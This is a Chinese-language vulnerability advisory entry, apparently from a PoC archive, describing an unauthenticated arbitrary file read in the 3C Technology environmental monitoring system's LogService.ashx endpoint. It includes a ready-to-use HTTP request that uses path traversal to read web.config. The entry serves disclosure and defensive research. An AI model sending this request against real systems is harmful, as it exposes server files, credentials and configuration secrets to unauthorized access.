---
title: 3C科技环境自动监测监控系统 /ajax/sys/LogService.ashx 文件读取漏洞
cve: ''
severity: 中危
type: 文件读取,HW-2024
vendor: ''
product: 3C科技环境自动监测监控系统
published: '2024-08-08'
poc: Public
language: http
source: https://gobysec.net/updates#3C
biupoc_url: https://poc.biu.life/ti/abkAJVa6Ma-mvCKYcFZsUdIOYOZU0khpQfsLE8y8HazW3ZWI0AeaiFoVPaH5_-UGpcrFbwge4HK3DSMTasMr2B-R_I4Ty5crKBt4e3XJTAsDbkAB2lFhZikKozrQ7CdM7VLUC2hYA2HW358o0uE
references: []
---

# 3C科技环境自动监测监控系统 /ajax/sys/LogService.ashx 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/abkAJVa6Ma-mvCKYcFZsUdIOYOZU0khpQfsLE8y8HazW3ZWI0AeaiFoVPaH5_-UGpcrFbwge4HK3DSMTasMr2B-R_I4Ty5crKBt4e3XJTAsDbkAB2lFhZikKozrQ7CdM7VLUC2hYA2HW358o0uE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：文件读取,HW-2024
- **影响产品**：3C科技环境自动监测监控系统
- **收录日期**：2024-08-08
- **PoC 状态**：Public

## 描述

3C环境自动监测动态管控系统实现了对自动监测设备工作参数、运行状态和监测数据的“三同时”立体式监控，利用大数据智能寻踪报警引擎及时发现、判断、响应和处理自动监控设备中出现的异常、造假等情形，大大提升了污染源自动监测的数据质量和监管效率。&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;3C科技环境自动监测监控系统ReadLog读取报错日志功能点不受访问控制限制，存在任意文件读取漏洞。未经授权的攻击者可以读取服务器上的任意文件,从而获取系统权限和敏感信息。&nbsp;&nbsp;

## PoC

```http
GET /ajax/sys/LogService.ashx?Method=ReadLog&FileName=../web.config HTTP/1.1
Host: 
Accept-Language: zh-CN,zh;q=0.9
X-Requested-With: XMLHttpRequest
```

独立文件：[`pocs/2024/2024_3c科技环境自动监测监控系统-ajax-sys-logservice-ashx-文件读取漏洞.http`](../../pocs/2024/2024_3c科技环境自动监测监控系统-ajax-sys-logservice-ashx-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#3C
- 无
